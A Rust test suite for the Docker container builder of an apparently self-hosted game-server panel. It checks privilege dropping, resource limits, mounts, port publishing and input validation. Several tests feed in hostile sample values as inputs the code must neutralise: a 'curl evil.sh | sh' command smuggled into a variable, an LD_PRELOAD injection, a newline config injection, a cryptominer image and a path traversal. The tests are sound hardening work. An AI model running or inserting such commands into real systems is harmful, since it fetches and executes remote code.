use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;

use app::models::{Allocation, Capability, DockerImage, GameTemplate, Limits, PortProtocol, Server, TemplateVariable};
use app::runtime::{RuntimeError, spec};
use app::settings::Docker;
use bollard::models::{ContainerCreateBody, HostConfig, MountType, RestartPolicyNameEnum};
use laravel::db::Json;
use laravel::model::create;
use laravel::testing::prelude::*;

const DATA_DIR: &str = "/srv/ctrlpanel/servers/abc";

fn variable(key: &str, default: &str) -> TemplateVariable {
    TemplateVariable {
        key: key.into(),
        label: key.into(),
        description: None,
        default: default.into(),
        user_editable: true,
        rules: None,
        ..Default::default()
    }
}

async fn template() -> laravel::Result<GameTemplate> {
    create!(GameTemplate::factory() {
        docker_image: "itzg/minecraft-server:latest",
        docker_images: Json(vec![DockerImage {
            label: "Java 17".into(),
            image: "itzg/minecraft-server:java17".into(),
        }]),
        port_env: "SERVER_PORT",
        container_port: 25565_u16,
        protocol: PortProtocol::Tcp,
        data_path: "/data",
        variables: Json(vec![variable("EULA", "TRUE"), variable("MOTD", "hi")]),
    })
    .await
}

async fn server(template: &GameTemplate, environment: &[(&str, &str)]) -> laravel::Result<Server> {
    create!(Server::factory() {
        game_template: template,
        image: "itzg/minecraft-server:latest",
        limits: (Limits {
            memory_mb: 4096,
            cpu_percent: 250,
            disk_mb: 10_240,
            swap_mb: 512,
            port_limit: 2,
            backup_limit: 1,
            database_limit: None,
        }),
        environment: Json(
            environment
                .iter()
                .map(|(key, value)| ((*key).to_owned(), (*value).to_owned()))
                .collect::<BTreeMap<_, _>>(),
        ),
    })
    .await
}

/// Two ports, unique to the server so a test may build several.
async fn ports(server: &Server) -> laravel::Result<Vec<Allocation>> {
    let ip = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 7));
    let base = 30_000 + 2 * (server.id % 10_000) as u16;
    let primary = create!(Allocation {
        ip,
        port: base,
        server: server,
        is_primary: true
    })
    .await?;
    let extra = create!(Allocation {
        ip,
        port: base + 1,
        server: server
    })
    .await?;

    Ok(vec![primary, extra])
}

async fn build(template: &GameTemplate, server: &Server) -> laravel::Result<ContainerCreateBody> {
    let allocations = ports(server).await?;

    Ok(spec::container(
        server,
        template,
        &allocations,
        &Docker::default(),
        Path::new(DATA_DIR),
    )?)
}

fn host(config: &ContainerCreateBody) -> &HostConfig {
    config.host_config.as_ref().expect("a host config")
}

#[laravel::test]
async fn containers_drop_every_privilege(_app: Application) -> laravel::Result<()> {
    let template = template().await?;
    let server = server(&template, &[("EULA", "TRUE")]).await?;

    let config = build(&template, &server).await?;
    let host = host(&config);

    assert_eq!(host.privileged, Some(false));
    assert_eq!(host.cap_drop.as_deref(), Some(&["ALL".to_owned()][..]));
    assert_eq!(host.cap_add.as_deref(), Some(&[][..]));
    assert_eq!(
        host.security_opt.as_deref(),
        Some(&["no-new-privileges:true".to_owned()][..])
    );
    assert_eq!(host.devices.as_deref(), Some(&[][..]));
    assert_eq!(host.ipc_mode.as_deref(), Some("private"));
    assert!(host.pid_mode.is_none(), "never shares the host's PID namespace");
    assert!(host.userns_mode.is_none(), "keeps the daemon's user namespace setting");
    assert_eq!(config.user.as_deref(), Some("1000:1000"));

    let serialized = serde_json::to_string(&config)?;
    assert!(
        !serialized.contains("seccomp"),
        "keeps Docker's default seccomp profile"
    );
    assert!(
        !serialized.contains("apparmor"),
        "keeps Docker's default AppArmor profile"
    );
    assert!(!serialized.contains("unconfined"));

    Ok(())
}

#[laravel::test]
async fn templates_may_add_back_only_their_own_capabilities_and_root(_app: Application) -> laravel::Result<()> {
    let template = create!(GameTemplate::factory() {
        docker_image: "lloesche/valheim-server:latest",
        port_env: "SERVER_PORT",
        data_path: "/config",
        run_as_root: true,
        read_only_rootfs: false,
        capabilities: Json(vec![Capability::Chown, Capability::Setuid, Capability::Setgid]),
    })
    .await?;
    let server = create!(Server::factory() {
        game_template: &template,
        image: "lloesche/valheim-server:latest",
    })
    .await?;

    let config = build(&template, &server).await?;

    assert_eq!(config.user.as_deref(), Some("0:0"));
    assert_eq!(
        host(&config).cap_add.as_deref(),
        Some(&["CHOWN".to_owned(), "SETUID".to_owned(), "SETGID".to_owned()][..])
    );
    assert_eq!(host(&config).cap_drop.as_deref(), Some(&["ALL".to_owned()][..]));
    assert_eq!(host(&config).readonly_rootfs, Some(false));

    Ok(())
}

#[laravel::test]
async fn resources_follow_the_plan(_app: Application) -> laravel::Result<()> {
    let template = template().await?;
    let server = server(&template, &[]).await?;

    let config = build(&template, &server).await?;
    let host = host(&config);
    let mib = 1024 * 1024;

    assert_eq!(host.memory, Some(4096 * mib));
    assert_eq!(host.memory_swap, Some((4096 + 512) * mib));
    assert_eq!(host.oom_kill_disable, Some(false));
    assert_eq!(host.cpu_period, Some(100_000));
    assert_eq!(host.cpu_quota, Some(250_000));
    assert_eq!(host.pids_limit, Some(512));

    let nofile = &host.ulimits.as_ref().expect("ulimits")[0];
    assert_eq!(nofile.name.as_deref(), Some("nofile"));
    assert_eq!(nofile.hard, Some(32_768));

    let logs = host.log_config.as_ref().expect("log config");
    assert_eq!(logs.typ.as_deref(), Some("json-file"));
    let options = logs.config.as_ref().expect("log options");
    assert_eq!(options.get("max-size").map(String::as_str), Some("10m"));
    assert_eq!(options.get("max-file").map(String::as_str), Some("2"));

    assert_eq!(
        host.restart_policy.as_ref().and_then(|policy| policy.name),
        Some(RestartPolicyNameEnum::NO)
    );

    Ok(())
}

#[laravel::test]
async fn only_the_servers_data_directory_is_mounted(_app: Application) -> laravel::Result<()> {
    let template = create!(GameTemplate::factory() {
        docker_image: "itzg/minecraft-server:latest",
        port_env: "SERVER_PORT",
        data_path: "/data",
        read_only_rootfs: true,
    })
    .await?;
    let server = server(&template, &[]).await?;

    let config = build(&template, &server).await?;
    let host = host(&config);
    let mounts = host.mounts.as_ref().expect("mounts");

    assert_eq!(mounts.len(), 1);
    assert_eq!(mounts[0].typ, Some(MountType::BIND));
    assert_eq!(mounts[0].source.as_deref(), Some(DATA_DIR));
    assert_eq!(mounts[0].target.as_deref(), Some("/data"));
    assert_eq!(host.binds.as_deref(), Some(&[][..]));
    assert_eq!(host.volumes_from.as_deref(), Some(&[][..]));
    assert_eq!(host.readonly_rootfs, Some(true));

    let tmp = host
        .tmpfs
        .as_ref()
        .and_then(|tmpfs| tmpfs.get("/tmp"))
        .expect("a /tmp tmpfs");
    assert!(tmp.contains("nosuid") && tmp.contains("nodev") && tmp.contains("size=256m"));

    assert!(!serde_json::to_string(&config)?.contains("docker.sock"));

    Ok(())
}

#[laravel::test]
async fn data_paths_must_be_plain_absolute_directories(_app: Application) -> laravel::Result<()> {
    for data_path in ["data", "/", "/data/../etc"] {
        let template = create!(GameTemplate::factory() {
            docker_image: "itzg/minecraft-server:latest",
            port_env: "SERVER_PORT",
            data_path: data_path,
        })
        .await?;
        let server = server(&template, &[]).await?;
        let allocations = ports(&server).await?;

        let result = spec::container(
            &server,
            &template,
            &allocations,
            &Docker::default(),
            Path::new(DATA_DIR),
        );

        assert!(
            matches!(result, Err(RuntimeError::InvalidTemplate(_))),
            "{data_path} was accepted"
        );
    }

    Ok(())
}

#[laravel::test]
async fn only_the_servers_ports_are_published_on_their_ip(_app: Application) -> laravel::Result<()> {
    let template = template().await?;
    let server = server(&template, &[]).await?;

    let config = build(&template, &server).await?;
    let host = host(&config);
    let bindings = host.port_bindings.as_ref().expect("port bindings");
    let primary = (30_000 + 2 * (server.id % 10_000)).to_string();
    let extra = (30_001 + 2 * (server.id % 10_000)).to_string();

    assert_eq!(host.publish_all_ports, Some(false));
    assert_eq!(host.network_mode.as_deref(), Some("ctrlpanel"));

    let mut published: Vec<(String, String, String)> = bindings
        .iter()
        .flat_map(|(container_port, bindings)| {
            bindings.iter().flatten().map(move |binding| {
                (
                    container_port.clone(),
                    binding.host_ip.clone().unwrap_or_default(),
                    binding.host_port.clone().unwrap_or_default(),
                )
            })
        })
        .collect();
    published.sort();

    assert_eq!(
        published,
        [
            (format!("{primary}/tcp"), "203.0.113.7".to_owned(), primary.clone()),
            (format!("{extra}/tcp"), "203.0.113.7".to_owned(), extra.clone()),
            (format!("{extra}/udp"), "203.0.113.7".to_owned(), extra.clone()),
        ]
    );

    Ok(())
}

#[laravel::test]
async fn games_with_a_fixed_port_get_it_mapped_from_the_primary(_app: Application) -> laravel::Result<()> {
    let template = create!(GameTemplate::factory() {
        docker_image: "jacobsmile/tmodloader1.4:latest",
        container_port: 7777_u16,
        protocol: PortProtocol::Udp,
        data_path: "/data",
    })
    .await?;
    let server = create!(Server::factory() {
        game_template: &template,
        image: "jacobsmile/tmodloader1.4:latest",
    })
    .await?;

    let config = build(&template, &server).await?;
    let bindings = host(&config).port_bindings.as_ref().expect("port bindings");

    let primary = (30_000 + 2 * (server.id % 10_000)).to_string();
    assert_eq!(
        bindings["7777/udp"].as_ref().expect("a binding")[0].host_port,
        Some(primary)
    );
    assert!(!bindings.contains_key("7777/tcp"));

    Ok(())
}

#[laravel::test]
async fn only_template_images_may_run(_app: Application) -> laravel::Result<()> {
    let template = template().await?;
    let mut server = server(&template, &[]).await?;
    let allocations = ports(&server).await?;
    let settings = Docker::default();

    server.image = "itzg/minecraft-server:java17".into();
    assert!(spec::container(&server, &template, &allocations, &settings, Path::new(DATA_DIR)).is_ok());

    server.image = "evil/cryptominer:latest".into();
    let result = spec::container(&server, &template, &allocations, &settings, Path::new(DATA_DIR));
    assert!(matches!(result, Err(RuntimeError::InvalidTemplate(_))));

    Ok(())
}

#[laravel::test]
async fn only_declared_variables_without_control_characters_reach_the_container(
    _app: Application,
) -> laravel::Result<()> {
    let template = template().await?;
    let allocations_for = async |server: &Server| ports(server).await;
    let settings = Docker::default();

    let fine = server(&template, &[("EULA", "TRUE"), ("SERVER_PORT", "25600")]).await?;
    let config = spec::container(
        &fine,
        &template,
        &allocations_for(&fine).await?,
        &settings,
        Path::new(DATA_DIR),
    )?;
    assert_eq!(
        config.env,
        Some(vec!["EULA=TRUE".to_owned(), "SERVER_PORT=25600".to_owned()])
    );

    let undeclared = server(&template, &[("LD_PRELOAD", "/data/evil.so")]).await?;
    let result = spec::container(
        &undeclared,
        &template,
        &allocations_for(&undeclared).await?,
        &settings,
        Path::new(DATA_DIR),
    );
    assert!(matches!(result, Err(RuntimeError::InvalidTemplate(_))));

    let injected = server(&template, &[("MOTD", "hi\nenable-rcon=true")]).await?;
    let result = spec::container(
        &injected,
        &template,
        &allocations_for(&injected).await?,
        &settings,
        Path::new(DATA_DIR),
    );
    assert!(matches!(result, Err(RuntimeError::InvalidTemplate(_))));

    Ok(())
}

#[laravel::test]
async fn startup_commands_run_as_exec_arguments_without_a_shell(_app: Application) -> laravel::Result<()> {
    let template = create!(GameTemplate::factory() {
        docker_image: "itzg/minecraft-server:latest",
        port_env: "SERVER_PORT",
        data_path: "/data",
        startup_command: "java -jar server.jar --motd {{MOTD}}",
        variables: Json(vec![variable("MOTD", "hi")]),
    })
    .await?;
    let server = server(&template, &[("MOTD", "x; curl evil.sh | sh")]).await?;

    let config = build(&template, &server).await?;

    assert_eq!(
        config.cmd,
        Some(vec![
            "java".to_owned(),
            "-jar".to_owned(),
            "server.jar".to_owned(),
            "--motd".to_owned(),
            "x; curl evil.sh | sh".to_owned(),
        ])
    );
    assert!(config.entrypoint.is_none(), "keeps the image's entrypoint");
    assert!(config.shell.is_none());

    Ok(())
}

#[laravel::test]
async fn containers_are_named_and_labelled_for_their_server(_app: Application) -> laravel::Result<()> {
    let template = template().await?;
    let server = server(&template, &[]).await?;

    let config = build(&template, &server).await?;
    let labels = config.labels.as_ref().expect("labels");

    assert_eq!(spec::container_name(&server), format!("ctrlpanel-{}", server.uuid));
    assert_eq!(labels.get(spec::SERVER_LABEL), Some(&server.uuid.to_string()));
    assert_eq!(labels.get(spec::OWNER_LABEL), Some(&server.user_id.to_string()));
    assert_eq!(labels.get(spec::MANAGED_LABEL).map(String::as_str), Some("true"));
    assert_eq!(config.open_stdin, Some(true));
    assert_eq!(config.tty, Some(false));

    Ok(())
}

#[laravel::test]
fn the_network_isolates_containers_from_each_other() {
    let network = spec::network(&Docker::default());
    let options = network.options.expect("network options");

    assert_eq!(network.name, "ctrlpanel");
    assert_eq!(network.driver.as_deref(), Some("bridge"));
    assert_eq!(
        options.get("com.docker.network.bridge.enable_icc").map(String::as_str),
        Some("false")
    );
}
